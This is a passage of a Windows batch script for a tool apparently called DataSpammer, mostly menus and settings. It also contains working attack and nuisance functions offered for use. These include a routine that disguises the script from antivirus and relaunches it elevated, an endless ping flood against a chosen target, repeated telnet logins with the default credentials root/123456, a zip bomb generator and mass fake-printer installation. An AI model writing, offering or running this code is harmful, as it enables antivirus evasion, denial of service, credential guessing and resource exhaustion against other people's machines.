    choice /C 12345S /T 120 /D S /M "Choose an Option from Above: "
        set _erl=%errorlevel%
        if %_erl%==1 goto start
        if %_erl%==2 goto settings
        if %_erl%==3 goto desktop_settings
        if %_erl%==4 explorer %repo_url% && %cls.debug% && goto menu
        if %_erl%==5 goto cancel
        if %_erl%==6 call :standby
    goto menu

:: --------------------------------------------------------------------------------------------------------------------------------------------------
:: --------------------------------------------------------------------------------------------------------------------------------------------------
:: --------------------------------------------------------------------------------------------------------------------------------------------------
:: ------------------------------------------------- Settings Start ---------------------------------------------------------------------------------
:: --------------------------------------------------------------------------------------------------------------------------------------------------
:: --------------------------------------------------------------------------------------------------------------------------------------------------
:: --------------------------------------------------------------------------------------------------------------------------------------------------



:settings
    call :log Opened_Settings INFO
    color
    %cls.debug% 
    %$Echo% "    ____       _   _   _ 
    %$Echo% "   / ___|  ___| |_| |_(_)_ __   __ _ ___
    %$Echo% "   \___ \ / _ \ __| __| | '_ \ / _` / __|
    %$Echo% "    ___) |  __/ |_| |_| | | | | (_| \__ \
    %$Echo% "   |____/ \___|\__|\__|_|_| |_|\__, |___/
    %$Echo% "                               |___/

    echo:
    call :sys_lt 1
    echo: 
    call :color _Blue "[1] Main Settings"
    call :sys_lt 1
    echo: 
    echo:
    call :sys_lt 1
    call :color _BrightMagenta "[2] Developer Options"
    call :sys_lt 1
    echo: 
    echo:
    call :sys_lt 1
    call :color _Blue "[3] Force Update Script"
    call :sys_lt 1
    echo: 
    echo:
    call :sys_lt 1
    call :color _Green "[4] Account"
    call :sys_lt 1
    echo: 
    echo:
    call :sys_lt 1
    call :color _Red "[5] Restart Script"
    call :sys_lt 1
    echo: 
    echo:
    call :sys_lt 1
    call :color _Yellow "[6] Advanced Options"    
    call :sys_lt 1
    echo: 
    echo:
    call :sys_lt 1
    echo [7] Go back
    call :sys_lt 1
    echo: 
    echo:
    call :sys_lt 1

    choice /C 1234567S /T 120 /D S  /M "Choose an Option from Above:"
        set _erl=%errorlevel%
        if %_erl%==1 goto main_settings
        if %_erl%==2 goto developer_options
        if %_erl%==3 call :update_script stable && goto cancel
        if %_erl%==4 goto login_setup
        if %_erl%==5 goto restart_script
        if %_erl%==6 goto advanced_options
        if %_erl%==7 goto menu
        if %_erl%==8 call :standby
    goto settings


:advanced_options
%cls.debug%
    echo:
    call :sys_lt 1
    echo: 
    call :sys_lt 1
    echo [1] Encrypt Files (Bypass most Antivirus detections)
    call :sys_lt 1
    echo: 
    call :sys_lt 1
    echo:
    call :sys_lt 1
    echo [2] Verbose Output
    call :sys_lt 1
    echo: 
    call :sys_lt 1
    echo:
    call :sys_lt 1
    echo [3] Monitor / Live Log
    call :sys_lt 1
    echo: 
    call :sys_lt 1
    echo:
    call :sys_lt 1
    echo [4] Download Wait.exe - Improve Speed / Wait Time - Source is at PIRANY1/wait.exe (Speed Improvement is not much faster, but may be more reliable depending on your system)
    call :sys_lt 1
    echo: 
    call :sys_lt 1
    echo:
    call :sys_lt 1
    echo [5] Custom Instruction File Menu (Beta)
    call :sys_lt 1
    echo: 
    call :sys_lt 1
    echo:
    call :sys_lt 1
    echo [6] Uninstall
    call :sys_lt 1
    echo: 
    call :sys_lt 1
    echo:
    call :sys_lt 1
    echo [7] Benchmark a Command (Beta)
    call :sys_lt 1
    echo: 
    call :sys_lt 1
    echo:
    call :sys_lt 1
    echo [8] Go back
    call :sys_lt 1
    echo: 
    call :sys_lt 1
    echo:
    call :sys_lt 1
    choice /C 12345678S /T 120 /D S  /M "Choose an Option from Above:"
        set _erl=%errorlevel%
        if %_erl%==1 goto encrypt
        if %_erl%==2 goto verbose_output_settings
        if %_erl%==3 goto monitor_settings
        if %_erl%==4 goto download_wait
        if %_erl%==5 goto cif_menu
        if %_erl%==6 goto sys_delete_script
        if %_erl%==7 goto benchmark
        if %_erl%==8 goto settings
        if %_erl%==9 call :standby
    goto advanced_options


:benchmark
    setlocal EnableDelayedExpansion
    echo Please enter the command you want to benchmark.
    echo (You can also use 'call :Label').
    echo.
    set /p "command=Command: "

    if not defined command (
        call :color _Red "No command provided." error
        %cls.debug%
        goto :benchmark
    )

    echo.
    echo How many times should the command be executed? 
    set /p "iterations=Iterations: "

    set /a "iterations=10000%iterations% %% 10000" 2>nul
    if !iterations! lss 1 set "iterations=1"

    echo.
    echo Benchmarking '%command%' with !iterations! iteration(s)...
    call :log Benchmarking_Command_%command%_Iterations_!iterations! INFO
    set "total=0"

    for /L %%i in (1,1,!iterations!) do (
        set "start_time=!time!"
        call %command%
        set "end_time=!time!"

        call :TimeDiffInMs "!start_time!" "!end_time!"
        
        set /a total+=timeDiffMs
    )

    if !total! gtr 0 (
        set /a average=total / iterations
    ) else (
        set "average=0"
    )

    echo.
    echo --------------------------------------
    echo Total Time (!iterations! runs): !total! ms
    echo Average Time per run: !average! ms
    echo --------------------------------------
    pause
    call :log Benchmark_Results_Command_"%command%"_Total_!total!ms_Average_!average!ms INFO
    call :clean_variables average total iterations command
    endlocal
    goto advanced_options


:cif_menu
    %cls.debug%
    echo:
    echo:
    echo [1] Enable Custom Instruction File Linking (Not Neccesary)
    call :sys_lt 1
    echo: 
    call :sys_lt 1
    echo:
    call :sys_lt 1
    echo [2] Manually Execute CIF Parsing
    call :sys_lt 1
    echo: 
    call :sys_lt 1
    echo:
    call :sys_lt 1
    echo [3] Go back
    choice /C 123S /T 120 /D S /M "Choose an Option from Above:"
        set _erl=%errorlevel%
        if %_erl%==1 goto custom_instruction_enable
        if %_erl%==2 (
            set /p "cif_path=Please enter the full path to your Custom Instruction File: "
            call :custom_instruction_read "%cif_path%" && goto cif_menu
        )
        if %_erl%==3 goto advanced_options
        if %_erl%==4 call :standby

:verbose_output_settings
    %cls.debug%
    
    echo -----------------------
    echo Verbose Output Settings
    echo -----------------------

    echo:
    if "%verbose%"=="1" (
        call :color _Green "Verbose Output is currently Enabled." okay
    ) else (
        call :color _Red "Verbose Output is currently Disabled." error
    )

    echo:
    call :color _Green "[1] Enable Verbose Output"
    call :sys_lt 1
    call :color _Red "[2] Disable Verbose Output"
    call :sys_lt 1
    call :color _Blue "[3] Go back"
    echo:
    choice /C 123S /T 120 /D S  /M "Choose an Option from Above:"
        set _erl=%errorlevel%
        if %_erl%==1 (
            %cls.debug%
            call :update_config "verbose" "" "1"
            call :color _Green "Verbose Output Enabled." okay
            call :sys_lt 5
            goto restart_script
        )
        if %_erl%==2 (
            %cls.debug%
            call :update_config "verbose" "" "0"
            call :color _Red "Verbose Output Disabled." error
            call :sys_lt 5
            goto restart_script
        )
        if %_erl%==3 goto advanced_options
        if %_erl%==4 call :standby
    goto verbose_output_settings

:download_wait
    %cls.debug%
    :: Download Wait.exe and Wait.exe Hash
    call :color _Green "Downloading wait.exe" pending
    bitsadmin /transfer upd "https://github.com/PIRANY1/wait-exe/raw/refs/heads/%branch%/bin/wait.exe" "%temp%\wait.exe" >nul
    if errorlevel 1 (
        %errormsg%
        call :color _Red "Download failed. " error
        exit /b 1
    )   
    call :color _Green "Downloading Hash" pending
    bitsadmin /transfer upd "https://github.com/PIRANY1/wait-exe/raw/refs/heads/%branch%/bin/wait.exe.sha256" "%temp%\wait.exe.sha256" >nul
    if errorlevel 1 (
        %errormsg%
        call :color _Red "Download failed. " error
        exit /b 1
    )  
    :: Compute Hashes
    call :hash_gen sha256_actual file "%temp%\wait.exe"
    for /f "tokens=1" %%H in ("%temp%\wait.exe.sha256") do (
        set sha256_expected=%%H
    )

    :: Compare Hashes
    if "%sha256_expected%" neq "%sha256_actual%" (
        %errormsg%
        call :color _Red "Download failed. " error
        call :color _Yellow "Hash mismatch! Expected: %sha256_expected%, but got: %sha256_actual%" warning
        goto menu
    )
        
    :: Move Wait.exe    
    %move_short% /Y "%temp%\wait.exe" "%~dp0\wait.exe" 
    if errorlevel 1 (
        %errormsg%
        call :color _Red "Failed to move wait.exe to script directory." error
        exit /b 1
    )
    call :color _Green "wait.exe installed successfully." okay
    call :color _Green "Restarting..." pending
    goto restart_script

:change_chcp
    %cls.debug%
    :: Change Codepage to allow for different character sets
    for /f "tokens=2 delims=:" %%A in ('chcp') do (
        set "chcp.value=%%A"
    )
    set "chcp.value=!chcp.value: =!"
    set "chcp.clean=!chcp.value:.=!"


    echo Current Codepage: !chcp.clean!
    echo Default Codepage: 65001
    echo:
    echo CHCP Values:
    echo 437	United States
    echo 850	Multilingual (Latin I)
    echo 852	Slavic (Latin II)	 
    echo 855	Cyrillic (Russian)	 
    echo 857	Turkish	 
    echo 860	Portuguese	 
    echo 861	Icelandic	 
    echo 863	Canadian-French	 
    echo 865	Nordic	 
    echo 866	Russian	 
    echo 869	Modern Greek	 
    echo 1252	West European Latin	 
    echo 65000	UTF-7 *	 
    echo 65001	UTF-8 * (Enabling this will enable Emojis Too)
    set /p chcp.var=Please enter the Codepage:
    call :update_config "chcp" "" "%chcp.var%" 
    goto restart_script

:change_color
    %cls.debug%
    :: Set Color Dialog
    echo:
    echo Currently Using Color: %color%
    echo:
    echo Color 02 = Black Background ^& Green Text
    echo 0 = Black       8 = Gray
    echo 1 = Blue        9 = Light Blue
    echo 2 = Green       A = Light Green
    echo 3 = Cyan        B = Light Cyan
    echo 4 = Red         C = Light Red
    echo 5 = Purple      D = Light Purple
    echo 6 = Yellow      E = Light Yellow
    echo 7 = Light Gray  F = White
    echo:
    set /p color.var=Please enter the Color Combination:
    call :update_config "color" "" "%color.var%"
    goto main_settings

:monitor_settings
    %cls.debug%
    if "%monitoring%"=="1" set "monitoring-status=call :color _Green "Monitoring is currently enabled." okay"
    if "%monitoring%"=="0" set "monitoring-status=call :color _Red "Monitoring is currently disabled." error"
    call :color _White "-----------------------"
    call :color _White "Monitor Socket Settings"
    call :color _White "-----------------------"

    echo:
    %monitoring-status%
    echo:
    call :color _Green "[1] Enable Monitor Socket"
    call :sys_lt 1
    call :color _Red "[2] Disable Monitor Socket"
    call :sys_lt 1
    call :color _White "[3] Go back"
    echo:
    choice /C 123S /T 120 /D S  /M "Choose an Option from Above:"
        set _erl=%errorlevel%
        if %_erl%==1 goto monitor_enable
        if %_erl%==2 (
            call :update_config "monitoring" "" "0"
            call :color _Green "Monitor Socket Disabled." okay
            call :sys_lt 2
            goto restart_script
        )
        if %_erl%==3 goto advanced_options
        if %_erl%==4 call :standby
    goto monitor_settings


:monitor_enable
    %cls.debug%
    if "%monitoring%"=="1" (
        call :color _Green "Monitor Socket is already enabled." okay
        call :sys_lt 2
        goto advanced_options
    ) else (
        echo The Monitoring Socket is based on a FIFO (First In First Out) Server that is Open Source and can be downloaded from GitHub.
        echo The FIFO Server manages the Inter Batch Communication which would otherwise only be possible with File I/O. 
        echo The Source Code for the FIFO Server is available at https://github.com/PIRANY1/SFPS
        echo The Monitoring Socket can be used to monitor the logs and output of DataSpammer in real time. 
        echo:
        call :color _Green "[1] Enable Monitor Socket"
        call :sys_lt 1
        echo:
        call :sys_lt 1
        call :color _Cyan "[2] Open Source Code"
        call :sys_lt 1
        echo:
        call :sys_lt 1
        call :color _White "[3] Go Back"
        echo:
        echo:
        choice /C 123S /T 120 /D S  /M "Choose an Option from Above:"
            set _erl=%errorlevel%
            if %_erl%==1 (
                call :update_config "monitoring" "" "1"
                call :color _Green "Monitor Socket Enabled in Direct Mode." okay
                call :sys_lt 2
                goto restart_script
            )
            if %_erl%==2 (
                explorer https://github.com/PIRANY1/SFPS
                goto monitor_enable
            )
            if %_erl%==3 goto monitor_settings
            if %_erl%==4 call :standby
        goto monitor_enable
    )


:login_setup
    %cls.debug%
    call :color _White "Logged in as %username_script%"
    echo:
    call :color _Green "[1] Create Account"
    call :sys_lt 1
    echo:
    call :sys_lt 1
    call :color _White "[2] Change Login"
    call :sys_lt 1
    echo:
    call :sys_lt 1
    call :color _Red "[3] Delete Login"
    call :sys_lt 1
    echo:
    call :sys_lt 1
    call :color _White "[4] Discard"
    echo:
    echo:
    choice /C 1234S /T 120 /D S  /M "Choose an Option from Above:"
        set _erl=%errorlevel%
        if %_erl%==1 goto login_create
        if %_erl%==2 (
            call :color _Yellow "Changing Login..." warning
            reg delete "HKCU\Software\DataSpammer" /v UsernameHash /f
            reg delete "HKCU\Software\DataSpammer" /v PasswordHash /f
            call :reg_hash_check_clear
            goto login_create
        )
        if %_erl%==3 (
            reg delete "HKCU\Software\DataSpammer" /v UsernameHash /f
            reg delete "HKCU\Software\DataSpammer" /v PasswordHash /f
            call :reg_hash_check_clear
            call :color _Green "Login Deleted Successfully." warning
            call :color _Yellow "Restarting Script..." warning
            call :sys_lt 1
            goto restart_script
        )
        if %_erl%==4 goto settings
        if %_erl%==5 call :standby
    goto login_setup
    

:login_create
    %cls.debug%
    :: Create new Login Hashes
    for /f "tokens=3" %%A in ('reg query "HKCU\Software\DataSpammer" /v UsernameHash 2^>nul') do set "storedhash=%%A"
    if defined storedhash call :color _Red "Account already exists." error && call :sys_lt 4 && goto login_setup

    :: Input Password & Username
    set /p "username_script=Please enter a Username: "
    set "username_script=%username_script: =%"

    for /f "delims=" %%a in ('%powershell_short% -Command "$pass = Read-Host 'Please enter your Password' -AsSecureString; [Runtime.InteropServices.Marshal]::PtrToStringAuto([Runtime.InteropServices.Marshal]::SecureStringToBSTR($pass))"') do set "password=%%a"

    call :color _Blue "Hashing the Username and Password..." pending
    set "_DS_USER=!username_script!"
    set "_DS_PASS=!password!"
    set "pscmd=$bytes = [System.Text.Encoding]::UTF8.GetBytes($env:_DS_USER); $sha = [System.Security.Cryptography.SHA256]::Create(); $hash = $sha.ComputeHash($bytes); ($hash | ForEach-Object { $_.ToString('x2') }) -join ''"
    for /f "usebackq delims=" %%a in (`%powershell_short% -Command "%pscmd%"`) do set "username_hash=%%a"

    set "pscmd=$bytes = [System.Text.Encoding]::UTF8.GetBytes($env:_DS_PASS); $sha = [System.Security.Cryptography.SHA256]::Create(); $hash = $sha.ComputeHash($bytes); ($hash | ForEach-Object { $_.ToString('x2') }) -join ''"
    for /f "usebackq delims=" %%a in (`%powershell_short% -Command "%pscmd%"`) do set "password_hash=%%a"
    set "_DS_USER="
    set "_DS_PASS="

    :: Save the hashed values in a secure location>%destination%
    echo UsernameHash: %username_hash% >%destination%
    echo PasswordHash: %password_hash% >%destination%

    call :color _Blue "Saving Secure Data..." pending
    reg add "HKCU\Software\DataSpammer" /v UsernameHash /t REG_SZ /d "%username_hash%" /f >%destination%
    reg add "HKCU\Software\DataSpammer" /v PasswordHash /t REG_SZ /d "%password_hash%" /f >%destination%
    call :reg_hash_check_clear
    %cls.debug%
    call :color _Green "Login Created Successfully." okay
    call :sys_lt 1
    goto restart_script

:encrypt
    %cls.debug%
    if "%is_compiled%"=="1" (
        call :color _Red "Script is compiled as an Executable." error
        call :color _Red "This Option is only available for uncompiled scripts." error
        call :color _Yellow "Returning..." pending
        goto advanced_options
    )
    :: Encrypt Script Files, to bypass Antivirus
    call :log Encrypting_Script WARN
    call :color _Blue "Encrypting..." pending
    call :sys_lt 1
    cd /d "%~dp0"
    call :ensure_writable "%~dp0" dir
    if errorlevel 1 (
        %errormsg%
        call :color _Red "Script directory is not writable. Cannot encrypt." error
        pause
        goto advanced_options
    )
    :: Version Update checks for this File
    reg add "HKCU\Software\DataSpammer" /v Token /t REG_SZ /d "%reg_hash%%random%" /f
    call :reg_hash_check_clear
    (
        @echo off
        cd /d "%~dp0"
        echo FF FE 0D 0A 63 6C 73 0D 0A > temp_hex.txt
        certutil -f -decodehex temp_hex.txt temp_prefix.bin
        move dataspammer.bat original_dataspammer.bat
        copy /b temp_prefix.bin + original_dataspammer.bat dataspammer.bat
        erase original_dataspammer.bat
        erase temp_hex.txt
        erase temp_prefix.bin
        Cipher /E dataspammer.bat
        cd /d "%~dp0"
        start %powershell_short% -Command "Start-Process 'dataspammer.bat' -Verb runAs"
        erase encrypt.bat
    ) > encrypt.bat
     
    start %powershell_short% -Command "Start-Process 'encrypt.bat' -Verb runAs"
    goto cancel




:switch_elevation
    %cls.debug%
    :: Switch Elevation Method
    echo Choose an Elevation method.
    echo: 
    echo Powershell is the default and recommended option.
    echo Sudo requires Windows 24H2 or higher and must be manually enabled.
    echo Gsudo is a third-party tool and must be installed manually.
    echo With Elevation turned off, some Functions may not work
    echo:
    call :color _Green "[1] Powershell"
    echo:
    call :color _White "[2] sudo (needs 24H2)"
    echo:
    call :color _White "[3] gsudo (/gerardog/gsudo)"
    echo:
    call :color _Yellow "[4] No Elevation (Not Recommended)" 
    echo:
    echo: 
    choice /C 1234S /T 120 /D S  /M "Choose an Option from Above:"
        set _erl=%errorlevel%
        if %_erl%==1 (
            call :log Changing_Elevation_to_pwsh WARN
            call :update_config "elevation" "" "pwsh"
            call :color _Green "Switched to Powershell Elevation." okay
            call :sys_lt 2
            goto restart_script
        )
        if %_erl%==2 goto switch_sudo_elevation
        if %_erl%==3 (
            call :log Chaning_Elevation_to_gsudo WARN
            call :update_config "elevation" "" "gsudo"
            call :color _Green "Switched to GSudo Elevation." okay
            call :sys_lt 2
            goto restart_script
        )
        if %_erl%==4 (
            call :log Chaning_Elevation_to_none WARN
            call :update_config "elevation" "" "off"
            call :color _Yellow "Switched to No Elevation. Some functions may not work properly." warning
            call :sys_lt 2
            goto restart_script
        )
        if %_erl%==5 call :standby
    goto switch_elevation

:switch_sudo_elevation
    :: Switch to Sudo Elevation
    :: Powershell Elevation is more reliable
    :: Windows will support sudo, starting in 24H2
    :: Check for Windows Version 24H2 or higher > where SUDO > start via sudo

    :: https://github.com/microsoft/sudo
    :: https://github.com/microsoft/sudo/blob/main/scripts/sudo.ps1
    :: Query Registry for Windows Version
    for /f "tokens=3" %%a in ('reg query "HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion" /v "ReleaseId"') do set "release-id=%%a"
    for /f "tokens=3" %%a in ('reg query "HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion" /v "CurrentBuild"') do set "build=%%a"
    
    echo: Version: %release-id% >%destination%
    echo: Build-Number: %build% >%destination%
    set /a min_build=25900
    if not %build% geq %min_build% (
        :: is lower than 24H2
        call :color _Yellow "You dont have 24H2" warning && pause && goto advanced_options
    )
    
    :: Check if Sudo is installed
    for /f "delims=" %%a in ('where sudo 2^>nul') do (
        set "where_output=%%a"
    )
    if not defined where_output (call :color _Yellow "You dont have sudo enabled" warning && pause && goto advanced_options)

    :: Switch to Sudo
    call :log Chaning_Elevation_to_sudo WARN
    call :update_config "elevation" "" "sudo"
    call :color _Green "Switched to Sudo Elevation." okay
    call :sys_lt 2
    goto restart_script


:main_settings
    %cls.debug%
    echo [1] Default Filename
    call :sys_lt 1
    echo: 
    call :sys_lt 1
    echo [2] Switch Elevation Method (pwsh / sudo / gsudo)
    call :sys_lt 1
    echo: 
    call :sys_lt 1
    echo [3] Logging
    call :sys_lt 1
    echo: 
    call :sys_lt 1
    echo [4] Change Color
    call :sys_lt 1
    echo: 
    call :sys_lt 1
    echo [5] Change Codepage ( Emoji Support^! ) 
    call :sys_lt 1
    echo: 
    call :sys_lt 1
    echo [6] Go back
    choice /C 123456S /T 120 /D S  /M "Choose an Option from Above:"
        set _erl=%errorlevel%
        if %_erl%==1 (
            call :log Changing_Default_Filename WARN
            :df_filename_input
            set /p default-filename=Type in the Filename you want to use:
            call :fd_check file "!default-filename!"
            if "!errorlevel!"=="1" goto df_filename_input
            call :update_config "default-filename" "" "!default-filename!" 
            goto restart_script
        )
        if %_erl%==2 goto switch_elevation
        if %_erl%==3 goto settings_logging
        if %_erl%==4 goto change_color
        if %_erl%==5 goto change_chcp
        if %_erl%==6 goto settings        
        if %_erl%==7 call :standby
    goto main_settings


:settings_logging
    %cls.debug%
    call :log Opened_Logging_Settings INFO
    %cls.debug%
    if "%logging%"=="0" (
        set "settings.logging=Disabled"
    ) else if "%logging%"=="2" (
        set "settings.logging=Enabled (Only Critical)"
    ) else (
        set "settings.logging=Enabled"
    )
    echo Logging is currently: %settings.logging%
    echo:
    call :sys_lt 1
    call :color _Green "[1] Activate Logging"
    call :sys_lt 1
    echo:
    call :sys_lt 1
    call :color _Red "[2] Disable Logging"
    call :sys_lt 1
    echo:
    call :sys_lt 1
    call :color _Blue "[3] Open Log"
    call :sys_lt 1
    echo:
    call :sys_lt 1
    call :color _Yellow "[4] Clear Log"
    call :sys_lt 1
    echo:
    call :sys_lt 1
    call :color _White "[5] Go Back"
    call :sys_lt 1
    echo:
    echo:
    choice /C 12345S /T 120 /D S  /M "Choose an Option from Above:"
        set _erl=%errorlevel%
        if %_erl%==1 (
            echo Do you want to set Logging to Only ERRORs / WARNs or General?
            choice /C CG /M "(C)ritical / (G)eneral"
                set _erl=!errorlevel!
                if !_erl!==1 call :update_config "logging" "" "2"
                if !_erl!==2 call :update_config "logging" "" "1"
            call :color _Green "Logging Enabled." okay
            call :sys_lt 2
            goto restart_script
        )
        if %_erl%==2 (
            if "%logging%"=="0" ( goto settings_logging )
            call :log Disabling_Logging WARN
            call :update_config "logging" "" "0"
            call :color _Green "Logging Disabled." okay
            call :sys_lt 2
            goto restart_script
        )
        if %_erl%==3 %cls.debug% && call :color _Blue "Opening Log..." pending & if exist "!folder!\!logfile!" ( notepad "!folder!\!logfile!" ) else ( call :color _Yellow "Log file does not exist yet." warning ) & pause && goto settings_logging
        if %_erl%==4 %cls.debug% && if exist "!folder!\!logfile!" ( %erase_short% "!folder!\!logfile!" ) && call :color _Yellow "Cleared Log." warning && pause && goto settings_logging
        if %_erl%==5 goto settings
        if %_erl%==6 call :standby
    goto settings_logging

:desktop_settings
    %cls.debug%
    echo:
    echo =====================
    echo Desktop Icon Settings
    echo =====================
    call :sys_lt 1
    echo:
    call :sys_lt 1
    call :color _Green "[1] Setup"
    echo:
    call :sys_lt 1
    call :color _Red "[2] Remove"
    echo:
    call :sys_lt 1
    call :color _Blue "[3] Back"
    echo:

    choice /C 123S /T 120 /D S  /M "Choose an Option from Above:"
        set _erl=%errorlevel%
        if %_erl%==1 (
            %cls.debug%
            call :ensure_writable "%USERPROFILE%\Desktop" dir
            set "targetShortcut=%USERPROFILE%\Desktop\DataSpammer.lnk"
            set "targetPath=%~f0"
            %powershell_short% -Command "$WshShell = New-Object -ComObject WScript.Shell; $Shortcut = $WshShell.CreateShortcut('%targetShortcut%'); $Shortcut.TargetPath = '%targetPath%'; $Shortcut.Save()"
            call :color _Green "Desktop Icon Created Successfully." okay
            goto menu
        )
        if %_erl%==2 (
            %cls.debug%
            if exist "%USERPROFILE%\Desktop\DataSpammer.lnk" %erase_short% "%USERPROFILE%\Desktop\DataSpammer.lnk" >nul
            call :color _Yellow "Desktop Icon Removed Successfully." warning
            goto settings
        )
        if %_erl%==3 goto menu
        if %_erl%==4 call :standby
    goto desktop_settings

:: --------------------------------------------------------------------------------------------------------------------------------------------------
:: --------------------------------------------------------------------------------------------------------------------------------------------------
:: --------------------------------------------------------------------------------------------------------------------------------------------------
:: ------------------------------------------------- Settings <_> Spams------------------------------------------------------------------------------
:: --------------------------------------------------------------------------------------------------------------------------------------------------
:: --------------------------------------------------------------------------------------------------------------------------------------------------
:: --------------------------------------------------------------------------------------------------------------------------------------------------



:start
    call :log Opened_Start INFO
    %cls.debug%

    set "where_output="
    for /f "delims=" %%a in ('where python 2^>nul') do (
        set "where_output=%%a"
    )
    if not defined where_output (set "python.line=") else ( set "python.line=[4] Python Scripts (Experimental)" ) 


:start_verified
    %cls.debug%
    %$Echo% "     ___        _   _
    %$Echo% "    / _ \ _ __ | |_(_) ___  _ __  ___ 
    %$Echo% "   | | | | '_ \| __| |/ _ \| '_ \/ __|
    %$Echo% "   | |_| | |_) | |_| | (_) | | | \__ \
    %$Echo% "    \___/| .__/ \__|_|\___/|_| |_|___/
    %$Echo% "         |_|

    call :color _Green "[1] Local Machine"
    call :sys_lt 1
    echo:
    call :sys_lt 1
    call :color _Cyan "[2] Internet"
    call :sys_lt 1
    echo:
    call :sys_lt 1
    call :color _White "[3] Go back"
    call :sys_lt 1
    if defined python.line (
        echo %python.line%
        call :sys_lt 1
        choice /C 1234S /T 120 /D S  /M "Choose an Option from Above:"
            set _erl=%errorlevel%
            if !_erl!==1 goto local_spams
            if !_erl!==2 goto internet_spams
            if !_erl!==3 goto menu
            if !_erl!==4 goto python_spams
            if !_erl!==5 call :standby
    ) else (
        echo:
        choice /C 123S /T 120 /D S  /M "Choose an Option from Above:"
            set _erl=%errorlevel%
            if !_erl!==1 goto local_spams
            if !_erl!==2 goto internet_spams
            if !_erl!==3 goto menu
            if !_erl!==4 call :standby
    )
    goto start_verified



:internet_spams
    %cls.debug%
    echo [1] SSH Test (Key-Auth or No Password)
    call :sys_lt 1
    echo:
    call :sys_lt 1
    echo [2] DNS Test
    call :sys_lt 1
    echo:
    call :sys_lt 1
    echo [3] FTP Test
    call :sys_lt 1
    echo:
    call :sys_lt 1
    echo [4] HTTP(S) Test
    call :sys_lt 1
    echo:
    call :sys_lt 1
    echo [5] Printer Test
    call :sys_lt 1
    echo:
    call :sys_lt 1
    echo [6] ICMP Test (ping)
    call :sys_lt 1
    echo:
    call :sys_lt 1
    echo [7] Telnet
    call :sys_lt 1
    echo:
    call :sys_lt 1
    echo [8] Printer List Test
    call :sys_lt 1
    echo:
    call :sys_lt 1
    echo [9] Go Back
    call :sys_lt 1
    echo:
    call :sys_lt 1
    echo:
    choice /C 123456789S /T 120 /D S  /M "Choose an Option from Above:"
        set _erl=%errorlevel%
        if %_erl%==1 goto ssh_spam
        if %_erl%==2 goto dns_spam
        if %_erl%==3 goto ftp_spam
        if %_erl%==4 goto https_spam
        if %_erl%==5 goto printer_spam
        if %_erl%==6 goto icmp_spam
        if %_erl%==7 goto telnet_spam
        if %_erl%==8 goto printer_list_spam
        if %_erl%==9 goto start_verified
        if %_erl%==10 call :standby
    goto internet_spams





:python_spams
    %cls.debug%
    echo [1] Zip Bomb Creator
    call :sys_lt 1
    echo:
    call :sys_lt 1
    echo [2] Go Back
    call :sys_lt 1
    echo:
    call :sys_lt 1
    echo:
    choice /C 12S /T 120 /D S  /M "Choose an Option from Above:"
        set _erl=%errorlevel%
        if %_erl%==1 goto python_zip_bomb
        if %_erl%==2 goto start_verified
        if %_erl%==3 call :standby
    goto python_spams


:python_zip_bomb
    set "zip_dir=%~dp0"
    call :ensure_writable "%zip_dir%" dir zip_dir "%LOCALAPPDATA%\DataSpammer"
    cd /d "!zip_dir!"

    :python_zip_bomb_sub
    call :filename_check zipname "Filename (with .zip): "
    set /P MB=Filesize (in MB): 
    set /P COUNT=How many Files in the Base layer?:
    set /A BYTES=%MB% * 1024 * 1024
    
    (
        echo import zipfile
        echo nullbytes = b'\x00' * %BYTES%
        echo filename = "%zipname%"
        echo with zipfile.ZipFile(filename, "w", compression=zipfile.ZIP_DEFLATED^) as zipf:
        echo ^    for i in range(%COUNT%):
        echo ^        zipf.writestr(f"data_%%03d.bin" %% i, nullbytes)
    ) > "!zip_dir!\zip.py"

    python "!zip_dir!\zip.py"
    %erase_short% "!zip_dir!\zip.py" >nul 2>&1
    call :done "Created ZIP bomb %zipname% in !zip_dir!"





:printer_list_spam
    %cls.debug%
    set /P printer.name=Enter the Printer Name:
    set /P printer.model=Enter the Modell(can be anything):
    set /P printer.count=Enter the Printer Count:
    for /L %%i in (1,1,%printer.count%) do (
        set "count=%%i"
        RUNDLL32 printui.dll,PrintUIEntry /if /b "!printer.name!!count!" /f "%windir%\inf\ntprint.inf" /m "%printer.model%"
        echo Added Printer !printer.name!!count!
    )
    call :done "The Script has added the Printer %printer.name% with the Model %printer.model% and the Count %printer.count%"
    



:telnet_spam
    %cls.debug%
    call :verify_command "Telnet Spam" "telnet"
    if "%errorlevel%"=="1" ( goto internet_spams )

    call :ensure_writable "%temp%" dir
    (
        echo root
        echo 123456
        echo exit
    ) > "%temp%\telnet_input.txt"

    set /P telnet.target=Enter the Target:
    set /P telnet.count=How many Requests should be made?: 

    for /L %%i in (1,1,%telnet.count%) do (
        telnet %telnet.target% 23 < "%temp%\telnet_input.txt"
    )
    
    del "%temp%\telnet_input.txt" >nul 2>&1
    call :log Finished_Telnet_Spam_on_%telnet.target% INFO
    call :done "The Script Tested the Telnet Server %telnet.target% with %telnet.count% Requests"


:icmp_spam
    %cls.debug%
    set /P icmp.target=Enter the Target:
    
    set /P icmp.rate=Enter the rate (milliseconds between requests):

    call :color _Red "Press CTRL+C to stop"
    call :sys_lt 3
    
    :icmp_loop
    "%ping%" %icmp.target% -n 1 -w %icmp.rate% >%destination%
    call :color _Red "Press CTRL+C to stop"
    call :log Sending_ICMP_Request_to_%icmp.target% INFO
    goto icmp_loop

    call :log Finished_ICMP_Spam_on_%icmp.target% INFO
    call :done "The Script Tested %icmp.target% with %icmp.rate% milliseconds interval"



:local_spams
    %cls.debug%
    echo Choose the Method you want to use:
    call :sys_lt 1
    echo:
    call :sys_lt 1
    echo [1] .txt Spam in custom Directory
    call :sys_lt 1
    echo:
    call :sys_lt 1
    echo [2] Desktop Icon Spam
    call :sys_lt 1
    echo:
    call :sys_lt 1
    echo [3] Startmenu Spam
    call :sys_lt 1
    echo:
    call :sys_lt 1
    echo [4] App-List Spam
    call :sys_lt 1
    echo:
    call :sys_lt 1
    echo [5] Encrypt / Decrypt File/Directory
    call :sys_lt 1
    echo:
    call :sys_lt 1
    call :color _Blue "[6] Go Back"
    echo:
    echo:
    echo:
    choice /C 123456S /T 120 /D S  /M "Choose an Option from Above:"
        set _erl=%errorlevel%
        if %_erl%==1 goto normal_text_spam
        if %_erl%==2 goto desktop_icon_spam
        if %_erl%==3 goto startmenu_spam
        if %_erl%==4 goto app_list_spam
        if %_erl%==5 goto crypt_spam
        if %_erl%==6 goto start_verified
        if %_erl%==7 call :standby
    goto local_spams





:crypt_spam
    %cls.debug%
    call :verify_command "Encrypt/Decrypt" "openssl"
